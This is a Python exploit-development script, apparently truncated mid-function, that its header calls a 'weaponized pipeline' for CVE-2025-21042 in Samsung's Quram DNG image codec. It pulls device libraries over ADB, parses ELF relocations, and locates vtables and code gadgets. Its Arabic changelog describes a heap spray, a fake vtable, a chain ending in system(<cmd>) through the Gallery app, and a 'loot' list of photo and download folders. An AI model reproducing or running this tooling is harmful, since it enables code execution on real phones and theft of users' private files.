#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
iioopp.py - CVE-2025-21042 weaponized pipeline. v12.0
v11.7:
  - مسار _ZTV هو الحاكم؛ RTTI ميت بنيويًا في المكتبات المجرّدة (لا _ZTI).
  - verify_sets يقبل المؤشرات الخارجية (__cxa_pure_virtual) ويحصي داخل نافذة
    48 خانة بعتبة 5 بدل التوقف عند أول مؤشر خارج .text.
  - ink64 يُنسخ من ink_data64 عند غيابه (نفس الكاشف).
  - find_vtables_relaxed يستخدم القفزة الصحيحة typeinfo -> vtable.
v11.8:
  - إطلاق Intent: عند SecurityException من --grant-read-uri-permission
    (shell لا يملك صلاحية الـ URI) يُعاد الإطلاق بلا المنح؛ Gallery يقرأ
    الـ URI بصلاحيته الذاتية.
v11.9:
  - الإطلاق بـ -f 0x10000000 وحدها: البتة 0x1 (GRANT_READ_URI_PERMISSION)
    تفرض فحص منح shell وترمي SecurityException قبل resolve على هذا الروم.
  - محدّد النشاط لا يُستبدل باسم كلاس التطبيق (ApplicationInfo:).
  - كشف quram يسقط إلى logcat لأن /proc/<pid>/maps ممنوع على shell.
v12.0:
  - logcat: dump واحد لكل دورة بدل واحد لكل pid، مقيد بـ -t ومهلة 8s.
  - poll_quram ينتهي بعد أول إصابة بمدة سماح 1.5s بدل --wait كاملًا.
  - trigger: انتظار قصير على resolver عند --package، وسقف --budget،
    و--fast يتخطى المصفوفة كليًا. مهلة am start -W صارت 25s مع وسم slow.
  - ^C يخرج نظيفًا بلا traceback.

البنية مطابقة لوصف Project Zero:
  - processArea: last_plane = image_planes + opcode_planes (بدون فحص) -> كتابة عند plane*2
  - 0x6666 على +0x0A/+0x0E عبر 0x2800..0x6400 (240 كائن)
  - TrimBounds spray بـ minVersion 0x01040001 لإسكات aboutToApply
  - MapTable عند 0x7800 لتحويل vtable الـ TrimBounds -> MapTable بدون تسريب ASLR
  - vtable مزيّف عند 0xf000، الرابع فيه بيتنادى
  - السلسلة بتنتهي بـ system(<cmd>) عبر libc delta

v11.6 (بعد فحص generated.dng التالف):
  - قوائم Opcode تُرمَّز Big-endian دائمًا (نص المواصفة: always big-endian بغضّ
    النظر عن ترتيب بايتات الملف). قبلها كان 51022 يُقرأ كـ 0x17000000 /
    0x06000000 = ملايين أوبكودات وهمية -> فشل التحليل وظهور الصورة تالفة.
  - OpcodeList3 = 51022 قياسي؛ 51010 احتياطي فقط، والمدقّق يتحقق من التطابق.
  - plane مطلق (off // vw) و planes = p-2 مطابقةً للعيّنة (5125:5123)؛ كان
    نسبيًا مع planes=1 فلا تُنفَّذ أي كتابة OOB إطلاقًا.
  - الحجم الافتراضي 1x1 ليبقى البافر في صنف scudo 0x40 مثل العيّنة.
  - الأوبكودات المجهولة paramSize=0 (16 بايت) مثل العيّنة (320004/20000).
  - المدقّق يرفض id/version غير معروفة (كاشف انعكاس الترميز).
"""
import struct
import argparse, hashlib, io, json, os, re, socket, struct, subprocess, sys, time, zipfile, zlib
from pathlib import Path

VERSION = "12.0"
WORK = Path("qrecon")
ADB = None
PATCH_FLOOR = (2025, 4, 1)

MIME = "image/x-adobe-dng"
DEV = "/sdcard/DCIM/qrecon.dng"
MS = "content://media/external/images/media"

QURAM = ["libimagecodec.quram.so", "libimagecodec_native.quram.so",
         "libsecjpegquram.so", "libSEF.so"]
APEX = ["/apex/com.android.runtime/lib64/bionic", "/apex/com.android.art/lib64"]
DIRS = {"arm64-v8a": ["/system/lib64", "/system_ext/lib64", "/vendor/lib64",
                      "/product/lib64"] + APEX,
        "armeabi-v7a": ["/system/lib", "/system_ext/lib", "/vendor/lib", "/product/lib"]}
LIBC_CAND = ["/system/lib64/libc.so", "/apex/com.android.runtime/lib64/bionic/libc.so",
             "/apex/com.android.runtime/lib/libc.so", "/system/lib/libc.so"]

PKGS = ["com.sec.android.gallery3d", "com.samsung.ipservice", "com.samsung.cmh",
        "com.samsung.android.providers.media", "com.android.providers.media.module",
        "com.samsung.android.photoretouching", "com.google.android.apps.photos"]

PROPS = ["ro.product.manufacturer", "ro.product.model", "ro.product.device",
         "ro.build.version.release", "ro.build.version.sdk", "ro.product.cpu.abi",
         "ro.build.version.security_patch", "ro.vendor.build.security_patch",
         "ro.build.display.id", "ro.build.fingerprint"]

DROP_STATIC = ["/sdcard/Download/.qr", "/sdcard/DCIM/.qr", "/data/local/tmp/.qr"]
APP_DROPS = ["/sdcard/Android/data/com.sec.android.gallery3d/files/.qr",
             "/sdcard/Android/data/com.samsung.ipservice/files/.qr",
             "/sdcard/Android/data/com.samsung.android.providers.media/files/.qr"]
DEFAULT_LOOT = ("/sdcard/DCIM/Camera /sdcard/DCIM/Screenshots "
                "/sdcard/Download /sdcard/Android/data/$PKG/files")

CLS = ("TrimBounds", "MapTable", "DeltaPerColumn")
# ترقيم OpcodeList من مستند المستوى الرابع: id -> (صنف، حجم التخصيص، رموز _ZTV)
ARM_OPCODES = {
    1: ("WarpRectilinear", 0x198, ("_ZTV29QuramDngOpcodeWarpRectilinear",)),
    2: ("WarpFisheye", 0xf8, ("_ZTV25QuramDngOpcodeWarpFisheye",)),
    3: ("FixVignetteRadial", 0x40, ("_ZTV31QuramDngOpcodeFixVignetteRadial",)),
    4: ("FixBadPixelsConstant", 0x20, ("_ZTV34QuramDngOpcodeFixBadPixelsConstant",)),
    5: ("FixBadPixelList", 0x20, ("_ZTV29QuramDngOpcodeFixBadPixelList",)),
    6: ("TrimBounds", 0x28, ("_ZTV24QuramDngOpcodeTrimBounds",)),
    7: ("MapTable", 0x44, ("_ZTV22QuramDngOpcodeMapTable",)),
    8: ("MapPolynomial", 0xb0, ("_ZTV27QuramDngOpcodeMapPolynomial",)),
    9: ("GainMap", 0x3c, ("_ZTV21QuramDngOpcodeGainMap",)),
    10: ("DeltaPerRow", 0x44, ("_ZTV25QuramDngOpcodeDeltaPerRow",)),
    11: ("DeltaPerColumn", 0x44, ("_ZTV28QuramDngOpcodeDeltaPerColumn",)),
    12: ("ScalePerRow", 0x40, ("_ZTV25QuramDngOpcodeScalePerRow",)),
    13: ("ScalePerColumn", 0x40, ("_ZTV28QuramDngOpcodeScalePerColumn",
                                  "_ZTV25QuramDngOpcodeScalePerRow")),
}
GOT_KEYS = {"qpng_check_fp_number": "check_fp", "qpng_write_IHDR": "write_ihdr",
            "qpng_read_data": "read_data", "__system_property_get": "sysprop"}
GADGET_KEYS = ("check_ihdr", "ink64", "ink_data64", "read_io2")
RELA_AARCH64 = {1025, 1026, 1027, 1028, 1029, 1031, 1032}
R_RELATIVE = 1027
REL_SYM = {257, 258, 1025}


def jw(name, obj):
    WORK.mkdir(exist_ok=True)
    p = WORK / name
    p.write_text(json.dumps(obj, indent=2, ensure_ascii=False))
    print(f"    -> {p}")
    return p


def jr(name):
    p = WORK / name
    return json.loads(p.read_text()) if p.exists() else None

class Adb:
    def __init__(self, serial=None):
        self.s = serial

    def run(self, *a, timeout=30):
        c = ["adb"] + (["-s", self.s] if self.s else []) + list(a)
        try:
            p = subprocess.run(c, capture_output=True, timeout=timeout)
            return (p.returncode, p.stdout.decode("utf-8", "replace"),
                    p.stderr.decode("utf-8", "replace"))
        except FileNotFoundError:
            return 127, "", "adb not found"
        except subprocess.TimeoutExpired:
            return 124, "", "timeout"

    def sh(self, c, **k):
        return self.run("shell", c, **k)

    def prop(self, k):
        return self.sh(f"getprop {k}")[1].strip()


def valid_elf(p):
    try:
        p = Path(p)
        return p.stat().st_size > 4096 and p.read_bytes()[:4] == b"\x7fELF"
    except OSError:
        return False


def pull_remote(remote, dest):
    tmp = "/data/local/tmp/.qr_" + os.path.basename(remote)
    dest = Path(dest)
    for cmd in (f"cat {remote} > {tmp}",
                f"su -c 'cat {remote} > {tmp}'",
                f"cp {remote} {tmp}"):
        ADB.sh(cmd)
        if ADB.run("pull", tmp, str(dest))[0] == 0 and valid_elf(dest):
            ADB.sh(f"rm -f {tmp}")
            return True, None
        if dest.exists() and not valid_elf(dest):
            dest.unlink()
    ADB.sh(f"rm -f {tmp}")
    return False, ADB.sh(f"ls -l {remote}")[1].strip() or "unreadable"


def pull_from_apk(pkg, name, dest):
    out = ADB.sh(f"pm path {pkg}")[1]
    apk = None
    for l in out.splitlines():
        if l.startswith("package:"):
            apk = l.split(":", 1)[1].strip()
            break
    if not apk:
        return False
    local = WORK / f"{pkg}.apk"
    if not local.exists() and ADB.run("pull", apk, str(local), timeout=240)[0] != 0:
        return False
    try:
        with zipfile.ZipFile(local) as z:
            for m in z.namelist():
                if m == name or m.endswith("/" + name):
                    Path(dest).write_bytes(z.read(m))
                    return valid_elf(dest)
    except Exception:
        return False
    return False

class Elf:
    is32 = False

    def __init__(self, path):
        self.raw = Path(path).read_bytes()
        self._need(0, 64)
        if self.raw[:4] != b"\x7fELF":
            raise ValueError("not ELF")
        if self.raw[4] != 2:
            raise ValueError("not ELF64")
        if self.raw[5] != 1:
            raise ValueError("big-endian")
        if self._u("<H", 0x12) != 183:
            raise ValueError("not AArch64")
        phoff, shoff = self._u("<Q", 0x20), self._u("<Q", 0x28)
        phsz, phn, shsz, shn, shstr = struct.unpack_from("<HHHHH", self.raw, 0x36)
        self.loads, self.notes, self.dyn, self.ranges = [], [], None, []
        for i in range(phn):
            t, f, o, va, pa, fs, ms, al = self._v("<IIQQQQQQ", phoff + i * phsz)
            if t == 1:
                self.loads.append((o, va, fs))
                self.ranges.append((va, ms))
            elif t == 2:
                self.dyn = (o, fs)
            elif t == 4:
                self.notes.append((o, fs))
        self.secs = []
        for i in range(shn):
            o = shoff + i * shsz
            nm, ty, fl, ad, of, sz, lk = self._v("<IIQQQQI", o)
            self.secs.append(dict(name=nm, type=ty, addr=ad, off=of, size=sz, link=lk))
        base = self.secs[shstr]["off"] if 0 < shstr < len(self.secs) else 0
        for s in self.secs:
            s["sname"] = self._z(base + s["name"]) if base else ""
        self._rel = None

    def _need(self, off, n):
        if off < 0 or n < 0 or off + n > len(self.raw):
            raise ValueError(f"read past EOF {off:#x}+{n}")

    def _u(self, fmt, off):
        self._need(off, struct.calcsize(fmt))
        return struct.unpack_from(fmt, self.raw, off)[0]

    def _v(self, fmt, off):
        self._need(off, struct.calcsize(fmt))
        return struct.unpack_from(fmt, self.raw, off)

    def _z(self, o):
        try:
            self._need(o, 1)
            return self.raw[o:self.raw.index(b"\x00", o)].decode("utf-8", "replace")
        except ValueError:
            return ""

    def _zva(self, va):
        """_z لكن بعنوان ظاهري: q() يرجع VA وليس إزاحة ملف."""
        try:
            return self._z(self.va2off(va))
        except ValueError:
            return ""

    def sec(self, n):
        return next((s for s in self.secs if s["sname"] == n), None)

    def off2va(self, o):
        for po, va, fs in self.loads:
            if po <= o < po + fs:
                return va + (o - po)
        raise ValueError(f"off {o:#x} unmapped")

    def va2off(self, va):
        for po, pva, fs in self.loads:
            if pva <= va < pva + fs:
                return po + (va - pva)
        for pva, ms in self.ranges:
            if pva <= va < pva + ms:
                for po, lva, _fs in self.loads:
                    if lva == pva:
                        return po + (va - pva)
        raise ValueError(f"va {va:#x} unmapped")

    def _symval(self, s, idx):
        if not (0 < s["link"] < len(self.secs)):
            return None
        symt = self.secs[s["link"]]
        if not (0 < symt["link"] < len(self.secs)):
            return None
        if idx * 24 + 24 > symt["size"]:
            return None
        return self._u("<Q", symt["off"] + idx * 24 + 8)

    def rela_map(self):
        out = {}
        for s in self.secs:
            if s["type"] == 4:
                for roff, info, add in self._rela_entries(s):
                    t = info & 0xFFFFFFFF
                    if t == R_RELATIVE:
                        out[roff] = add & 0xFFFFFFFFFFFFFFFF
                    elif t in REL_SYM:
                        v = self._symval(s, info >> 32)
                        if v is not None:
                            out[roff] = (v + add) & 0xFFFFFFFFFFFFFFFF
            elif s["type"] == 19 or s["sname"] == ".relr.dyn":
                self._relr(s, out)
        return out

    def _sleb(self, off):
        res = shift = 0
        while True:
            b = self._u("<B", off)
            off += 1
            res |= (b & 0x7F) << shift
            shift += 7
            if not b & 0x80:
                if b & 0x40:
                    res -= 1 << shift
                return res, off

    def _rela_entries(self, s):
        off, end = s["off"], s["off"] + s["size"]
        if self.raw[off:off + 4] != b"APS2":
            for i in range(0, s["size"] - 23, 24):
                yield self._v("<QQq", s["off"] + i)
            return
        off += 8
        roff = info = add = 0
        while off < end:
            d, off = self._sleb(off)
            roff += d
            d, off = self._sleb(off)
            info += d
            d, off = self._sleb(off)
            add += d
            yield roff & 0xFFFFFFFFFFFFFFFF, info & 0xFFFFFFFFFFFFFFFF, add

    def _addend(self, va):
        try:
            return self._u("<Q", self.va2off(va))
        except ValueError:
            return 0

    def _relr(self, s, out):
        off, end = s["off"], s["off"] + s["size"]
        if self.raw[off:off + 4] == b"APS2":
            off += 8
        where = 0
        while off + 8 <= end:
            ent = self._u("<Q", off)
            off += 8
            if not ent & 1:
                out[ent] = self._addend(ent)
                where = ent + 8
            else:
                for b in range(1, 64):
                    if ent >> b & 1:
                        a = where + (b - 1) * 8
                        out[a] = self._addend(a)
                where += 63 * 8

    def q(self, va):
        rel = getattr(self, "_rel", None)
        if rel is None:
            rel = self._rel = self.rela_map()
        if va in rel:
            return rel[va]
        try:
            return self._u("<Q", self.va2off(va))
        except ValueError:
            return 0

    def syms(self):
        out = {}
        for s in self.secs:
            if s["type"] not in (2, 11) or not (0 < s["link"] < len(self.secs)):
                continue
            stro = self.secs[s["link"]]["off"]
            for i in range(0, s["size"] - 23, 24):
                nm, info, oth, shn, val, sz = self._v("<IBBHQQ", s["off"] + i)
                if val:
                    out.setdefault(self._z(stro + nm), val)
        return out

    def relocs(self):
        out = {}
        for s in self.secs:
            if s["type"] != 4 or not (0 < s["link"] < len(self.secs)):
                continue
            symt = self.secs[s["link"]]
            if not (0 < symt["link"] < len(self.secs)):
                continue
            stro = self.secs[symt["link"]]["off"]
            for roff, info, _ in self._rela_entries(s):
                if (info & 0xFFFFFFFF) not in RELA_AARCH64:
                    continue
                idx = info >> 32
                if idx * 24 + 24 > symt["size"]:
                    continue
                nm = self._z(stro + self._u("<I", symt["off"] + idx * 24))
                if nm:
                    out.setdefault(nm, roff)
        return out


R_ARM_ABS32, R_ARM_RELATIVE, R_ARM_GLOB_DAT, R_ARM_JUMP_SLOT = 2, 23, 21, 22
ARM_REL_SYM = {R_ARM_ABS32, R_ARM_GLOB_DAT, R_ARM_JUMP_SLOT}


class Elf32:
    """ELF32 little-endian (armeabi-v7a). نفس واجهة Elf بقدر ما يستخدمه
    المحلل. يدعم REL (addend ضمني في موضع الترحيل) وRELA (addend صريح)،
    وr_offset دائمًا عنوان ظاهري لا إزاحة ملف."""

    is32 = True

    def __init__(self, path):
        self.raw = Path(path).read_bytes()
        self._need(0, 52)
        if self.raw[:4] != b"\x7fELF":
            raise ValueError("not ELF")
        if self.raw[4] != 1:
            raise ValueError("not ELF32")
        if self.raw[5] != 1:
            raise ValueError("big-endian")
        if self._u("<H", 0x12) != 40:
            raise ValueError("not ARM")
        phoff, shoff = self._u("<I", 0x1C), self._u("<I", 0x20)
        phes, phn, shes, shn, shstr = struct.unpack_from("<HHHHH", self.raw, 0x2A)
        self.loads, self.notes, self.dyn, self.ranges = [], [], None, []
        for i in range(phn):
            t, o, va, pa, fs, ms, fl, al = self._v("<IIIIIIII", phoff + i * phes)
            if t == 1:
                self.loads.append((o, va, fs))
                self.ranges.append((va, ms))
            elif t == 2:
                self.dyn = (o, fs)
            elif t == 4:
                self.notes.append((o, fs))
        self.secs = []
        for i in range(shn):
            o = shoff + i * shes
            nm, ty, fl, ad, of, sz, lk = self._v("<IIIIIII", o)
            self.secs.append(dict(name=nm, type=ty, addr=ad, off=of, size=sz, link=lk))
        base = self.secs[shstr]["off"] if 0 < shstr < len(self.secs) else 0
        for s in self.secs:
            s["sname"] = self._z(base + s["name"]) if base else ""
        self._rel = None

    def _need(self, off, n):
        if off < 0 or n < 0 or off + n > len(self.raw):
            raise ValueError(f"read past EOF {off:#x}+{n}")

    def _u(self, fmt, off):
        self._need(off, struct.calcsize(fmt))
        return struct.unpack_from(fmt, self.raw, off)[0]

    def _v(self, fmt, off):
        self._need(off, struct.calcsize(fmt))
        return struct.unpack_from(fmt, self.raw, off)

    def _z(self, o):
        try:
            self._need(o, 1)
            return self.raw[o:self.raw.index(b"\x00", o)].decode("utf-8", "replace")
        except ValueError:
            return ""

    def _zva(self, va):
        try:
            return self._z(self.va2off(va))
        except ValueError:
            return ""

    def sec(self, n):
        return next((s for s in self.secs if s["sname"] == n), None)

    def off2va(self, o):
        for po, va, fs in self.loads:
            if po <= o < po + fs:
                return va + (o - po)
        raise ValueError(f"off {o:#x} unmapped")

    def va2off(self, va):
        for po, pva, fs in self.loads:
            if pva <= va < pva + fs:
                return po + (va - pva)
        for pva, ms in self.ranges:
            if pva <= va < pva + ms:
                for po, lva, _fs in self.loads:
                    if lva == pva:
                        return po + (va - pva)
        raise ValueError(f"va {va:#x} unmapped")

    def _symval(self, s, idx):
        if not (0 < s["link"] < len(self.secs)):
            return None
        symt = self.secs[s["link"]]
        if idx * 16 + 16 > symt["size"]:
            return None
        return self._u("<I", symt["off"] + idx * 16 + 4)

    def _rel_entries(self, s):
        """REL = 8 بايت (r_offset,r_info)؛ RELA = 12 (مع r_addend)."""
        ent = 12 if s["type"] == 4 else 8
        for i in range(0, s["size"] - ent + 1, ent):
            if ent == 12:
                roff, info, add = self._v("<IIi", s["off"] + i)
                yield roff & 0xFFFFFFFF, info & 0xFFFFFFFF, add
            else:
                roff, info = self._v("<II", s["off"] + i)
                yield roff, info, None

    def _addend(self, va):
        """الكلمة المخزّنة في موضع الترحيل — va2off لأن r_offset عنوان."""
        try:
            return self._u("<I", self.va2off(va))
        except ValueError:
            return 0

    def rela_map(self):
        out = {}
        for s in self.secs:
            if s["type"] not in (4, 9):
                continue
            for roff, info, add in self._rel_entries(s):
                t = info & 0xFF
                if t == R_ARM_RELATIVE:
                    out[roff] = (self._addend(roff) + (add or 0)) & 0xFFFFFFFF
                elif t in ARM_REL_SYM:
                    v = self._symval(s, info >> 8)
                    if v is None:
                        continue
                    a = add if add is not None else self._addend(roff)
                    out[roff] = (v + a) & 0xFFFFFFFF
        return out

    def q(self, va):
        rel = getattr(self, "_rel", None)
        if rel is None:
            rel = self._rel = self.rela_map()
        if va in rel:
            return rel[va]
        try:
            return self._u("<I", self.va2off(va))
        except ValueError:
            return 0

    def syms(self):
        out = {}
        for s in self.secs:
            if s["type"] not in (2, 11) or not (0 < s["link"] < len(self.secs)):
                continue
            stro = self.secs[s["link"]]["off"]
            for i in range(0, s["size"] - 15, 16):
                nm, val = self._v("<II", s["off"] + i)
                if val:
                    out.setdefault(self._z(stro + nm), val)
        return out

    def relocs(self):
        out = {}
        for s in self.secs:
            if s["type"] not in (4, 9) or not (0 < s["link"] < len(self.secs)):
                continue
            symt = self.secs[s["link"]]
            if not (0 < symt["link"] < len(self.secs)):
                continue
            stro = self.secs[symt["link"]]["off"]
            for roff, info, _add in self._rel_entries(s):
                if (info & 0xFF) not in ARM_REL_SYM:
                    continue
                idx = info >> 8
                if idx * 16 + 16 > symt["size"]:
                    continue
                nm = self._z(stro + self._u("<I", symt["off"] + idx * 16))
                if nm:
                    out.setdefault(nm, roff)
        return out


def load_elf(p):
    head = Path(p).read_bytes()[:6]
    if head[:4] != b"\x7fELF":
        raise ValueError("not ELF")
    return (Elf32 if head[4] == 1 else Elf)(p)


def elf_class(p):
    try:
        return Path(p).read_bytes()[4]
    except OSError:
        return None


def _w(raw, o):
    return struct.unpack_from("<I", raw, o)[0]


def scan(raw, pat, start=0, end=None):
    end = len(raw) if end is None else min(end, len(raw))
    if "?" not in pat:
        return raw.find(bytes.fromhex(pat), start, end)
    n = len(pat) // 2
    bm = []
    for i in range(n):
        v = m = 0
        for j, ch in enumerate(pat[2 * i:2 * i + 2]):
            if ch == "?":
                continue
            v |= int(ch, 16) << (4 * (1 - j))
            m |= 0xF << (4 * (1 - j))
        bm.append((v, m))
    hv, hm = bm[0]
    i = start
    while i <= end - n:
        if (raw[i] & hm) == hv:
            ok = True
            for k, (v, m) in enumerate(bm):
                if k and (raw[i + k] & m) != v:
                    ok = False
                    break
            if ok:
                return i
        i += 1
    return -1

PATS = {"read_data": ["089c40f9f30300aa", "0?9c40f9f?0300aa"],
        "ink_data64": ["689644f981820091e00313aa00013fd6",
                       "689644f98?820091e0031?aa00013fd?"],
        "read_io2": ["681e40f9600640f9210040f900013fd6",
                     "681e40f9600640f9210040f900013fd?"]}

LDR_X = 0xF9400000
ADD_I = 0x91000000
BLR = 0xD63F0000
BL = 0x94000000
MOV_OBJ = 0xAA1303E0


def _is_ldr(v, base=None, dst=None):
    if (v & 0xFFC00000) != LDR_X:
        return False
    if base is not None and ((v >> 5) & 0x1F) != base:
        return False
    if dst is not None and (v & 0x1F) != dst:
        return False
    return True


def _is_add(v, base=None, dst=None):
    if (v & 0xFFC00000) != ADD_I:
        return False
    if base is not None and ((v >> 5) & 0x1F) != base:
        return False
    if dst is not None and (v & 0x1F) != dst:
        return False
    return True


def _is_blr(v, reg=None):
    if (v & 0xFFFFFC1F) != BLR:
        return False
    return reg is None or ((v >> 5) & 0x1F) == reg


def _is_mov_x0(v):
    """MOV x0, xN = ORR x0, XZR, xN (أي مصدر)."""
    return (v & 0xFFE0FFE0) == 0xAA0003E0 and (v & 0x1F) == 0


def find_check_ihdr(raw, lo, hi):
    for o in range(lo + 4, hi - 4, 4):
        if (_w(raw, o) & 0xFC000000) == BL and _is_mov_x0(_w(raw, o - 4)):
            return o
    return -1


def find_ink(raw, lo, hi):
    for o in range(lo, hi - 16, 4):
        if not _is_blr(_w(raw, o + 12)):
            continue
        t = (_w(raw, o + 12) >> 5) & 0x1F
        if (_is_ldr(_w(raw, o), dst=t) and _is_add(_w(raw, o + 4), base=t, dst=1)
                and _is_mov_x0(_w(raw, o + 8))):
            return o
    for o in range(lo, hi - 24, 4):
        for k in range(4, 25, 4):
            if o + k + 12 >= hi:
                break
            if not _is_blr(_w(raw, o + k + 12)):
                continue
            t = (_w(raw, o + k + 12) >> 5) & 0x1F
            ldr = add = -1
            for j in range(0, k, 4):
                if ldr < 0 and _is_ldr(_w(raw, o + j), dst=t):
                    ldr = j
                elif _is_add(_w(raw, o + j), base=t, dst=1):
                    add = j
            if ldr >= 0 and add >= 0:
                if any(_is_mov_x0(_w(raw, o + j)) for j in range(0, k, 4)):
                    return o + ldr
    return -1


def find_read_io(raw, lo, hi):
    for o in range(lo, hi - 16, 4):
        if (_is_blr(_w(raw, o + 12), 8) and _is_ldr(_w(raw, o), 19, 8)
                and _is_ldr(_w(raw, o + 4), 8, 6) and _is_ldr(_w(raw, o + 8), 0, 1)):
            return o
    return -1


FINDERS = {"check_ihdr": find_check_ihdr, "ink64": find_ink,
           "ink_data64": find_ink, "read_io2": find_read_io}


def load_sigs():
    sigs = {k: list(v) for k, v in PATS.items()}
    p = WORK / "sigs.json"
    if p.exists():
        try:
            for k, v in json.loads(p.read_text()).items():
                sigs[k] = [str(x) for x in v] + sigs.get(k, [])
        except Exception:
            pass
    return sigs

def find_rtti(e, cls):
    for k, v in e.syms().items():
        if k.startswith("_ZTI") and cls in k:
            return v
    return None


def ptr_runs(e):
    text = e.sec(".text")
    if not text:
        return []
    lo, hi = text["addr"], text["addr"] + text["size"]
    runs = []
    for s in e.secs:
        if s["type"] not in (1, 14) or not s["size"] or not s["addr"]:
            continue
        if lo <= s["addr"] < hi or s["size"] > 0x400000:
            continue
        cur = []
        for i in range(s["size"] // 8):
            va = s["addr"] + i * 8
            try:
                v = e.q(va)
            except ValueError:
                break
            if lo <= v < hi:
                cur.append((va, v))
            else:
                if cur:
                    runs.append(cur)
                cur = []
        if cur:
            runs.append(cur)
    return runs


def valid_rtti(e, ti):
    """typeinfo صالح: الاسم مرمّز بطوله المعلن. vptr النوع إمّا خارج ELF
    (DSO خارجي) أو داخل .text (libc++abi مدمج) — الحجب السابق لأي vptr
    داخل .text كان يرفض كل نوع صالح في المكتبات الثابتة."""
    text = e.sec(".text")
    try:
        namep = e.q(ti + (4 if getattr(e, "is32", False) else 8))
        nm = e._zva(namep)
    except (ValueError, IndexError):
        return False
    if not (4 < len(nm) < 96) or not nm[:1].isdigit():
        return False
    n = 0
    while n < len(nm) and nm[n].isdigit():
        n += 1
    if not n or int(nm[:n]) != len(nm) - n:
        return False
    try:
        vptr = e.q(ti)
    except ValueError:
        return True
    if not vptr:
        return True
    if text and text["addr"] <= vptr < text["addr"] + text["size"]:
        try:
            e.va2off(vptr)
        except ValueError:
            return False
    return True


def plausible_vt(e, vt):
    """تخطيط Itanium. 64-بت: [vt-16]=0, [vt-8]=typeinfo. 32-بت: [vt-8]=0,
    [vt-4]=typeinfo. [vt] أول دالة."""
    text = e.sec(".text")
    if not text:
        return False
    w = 4 if getattr(e, "is32", False) else 8
    if vt < 2 * w:
        return False
    try:
        ti = e.q(vt - w)
        first = e.q(vt)
    except ValueError:
        return False
    try:
        o2t = e.q(vt - 2 * w)
    except ValueError:
        o2t = 0
    if not getattr(e, "is32", False) and o2t >> 63:
        o2t -= 1 << 64
    if o2t and (o2t % w or abs(o2t) > 0x1000):
        return False
    if not (text["addr"] <= first < text["addr"] + text["size"]):
        return False
    return valid_rtti(e, ti) if ti else True


def vtables_after(e, rtti, window=0x400):
    """يبحث عن pointers للـ typeinfo ثم يعيد vtable = الموضع + 8 (بعد typeinfo)."""
    text = e.sec(".text")
    if not text or not rtti:
        return []
    out = []
    for s in e.secs:
        if s["type"] not in (1, 14) or not s["size"] or not s["addr"]:
            continue
        if not (s["addr"] - 8 <= rtti < s["addr"] + s["size"]):
            continue
        va = max(s["addr"], rtti - window)
        end = min(s["addr"] + s["size"], rtti + window)
        while va + 8 <= end:
            try:
                if e.q(va) == rtti and plausible_vt(e, va + 8):
                    out.append(va + 8)
            except ValueError:
                break
            va += 8
    return out


def rtti_from_ztv(e, ztv):
    if ztv < 16:
        return None
    try:
        ti = e.q(ztv - 8)
    except ValueError:
        return None
    return ti if valid_rtti(e, ti) else None


def rtti_by_name(e, cls):
    """يبحث عن typeinfo بالاسم: مع بادئة الطول Itanium أو بدونها (مدمج)."""
    full = f"QuramDngOpcode{cls}"
    needles = [(str(len(full)) + full + "\x00").encode(), (full + "\x00").encode()]
    for s in e.secs:
        if s["type"] not in (1, 14, 3) or not s["size"]:
            continue
        for needle in needles:
            i = e.raw.find(needle, s["off"], s["off"] + s["size"])
            while i >= 0:
                try:
                    nameva = e.off2va(i)
                except ValueError:
                    i = e.raw.find(needle, i + 1, s["off"] + s["size"])
                    continue
                for t in e.secs:
                    if t["type"] not in (1, 14) or not t["size"] or not t["addr"]:
                        continue
                    for k in range(t["size"] // 8):
                        va = t["addr"] + k * 8
                        try:
                            if e.q(va) != nameva:
                                continue
                        except ValueError:
                            break
                        ti = va - 8
                        if valid_rtti(e, ti):
                            return ti
                i = e.raw.find(needle, i + 1, s["off"] + s["size"])
    return None


def find_ztv(e, cls):
    """vtable عبر رمز _ZTV — لا يحتاج typeinfo (رموز _ZTI مستوردة هنا = 0)."""
    want = f"QuramDngOpcode{cls}"
    full = f"_ZTV{len(want)}{want}"
    syms = e.syms()
    for k, v in syms.items():
        if k.split("@")[0] == full:
            return v
    for k, v in syms.items():
        if k.startswith("_ZTV") and cls in k:
            return v
    return None


def rtti_by_ptr(e, cls):
    """يجد typeinfo بمسح مؤشرات الاسم: يطابق نص الاسم المقروء من الهدف،
    فلا يعتمد على عنوان السلسلة (النسخة في .dynstr لا يشير إليها أحد)."""
    want = f"QuramDngOpcode{cls}"
    full = f"{len(want)}{want}"
    for s in e.secs:
        if s["type"] not in (1, 14) or not s["size"] or not s["addr"]:
            continue
        for k in range(s["size"] // 8):
            va = s["addr"] + k * 8
            try:
                nm = e._zva(e.q(va))
            except (ValueError, IndexError):
                continue
            if nm != full:
                continue
            ti = va - 8
            if valid_rtti(e, ti):
                return ti
    return None


def jump_handlers(e, table_va, base_va, n=13):
    try:
        to = e.va2off(table_va)
    except ValueError:
        return {}
    return {i: base_va + (e.raw[to + i] << 2) for i in range(n)}


def _adr_va(e, off, w):
    """ADR Xd, label -> VA مطلق."""
    imm = (((w >> 5) & 0x7FFFF) << 2) | ((w >> 29) & 3)
    imm = (imm ^ 0x100000) - 0x100000
    try:
        return (e.off2va(off) & ~3) + imm
    except ValueError:
        return None


def _resolve_reg(e, off, reg, limit=64):
    """يبحث خلف off عن تحميل reg عبر ADR أو ADRP(+ADD)."""
    raw = e.raw
    for j in range(4, limit + 1, 4):
        o = off - j
        if o < 0:
            break
        w = _w(raw, o)
        if (w & 0x1F) != reg:
            continue
        if (w & 0x9F000000) == 0x10000000:
            va = _adr_va(e, o, w)
            if va is not None:
                return va
        elif (w & 0x9F000000) == 0x90000000:
            imm = (((w >> 5) & 0x7FFFF) << 2) | ((w >> 29) & 3)
            imm = (imm ^ 0x100000) - 0x100000
            try:
                page = (e.off2va(o) & ~0xFFF) + (imm << 12)
            except ValueError:
                continue
            for k in range(4, 17, 4):
                a = _w(raw, o + k)
                if (a & 0xFFC00000) != ADD_I or (a & 0x1F) != reg:
                    continue
                return page + ((a >> 10) & 0xFFF)
    return None


def find_jump_table(e, lo, hi):
    """مُوزِّع أوبكودات: ldrb Wt,[Xtab,Xidx] / add Xt,Xtab,Xidx / br Xt."""
    raw, text = e.raw, e.sec(".text")
    if not text:
        return None, None, 0
    tlo, thi = text["addr"], text["addr"] + text["size"]
    for o in range(lo + 48, hi - 4, 4):
        br = _w(raw, o)
        if (br & 0xFFFFFC1F) != 0xD61F0000:
            continue
        rt = (br >> 5) & 0x1F
        if rt == 31:
            continue
        add = None
        for g in (4, 8):
            w = _w(raw, o - g)
            if (w & 0xFFE00C00) != 0x8B000000 or (w & 0x1F) != rt:
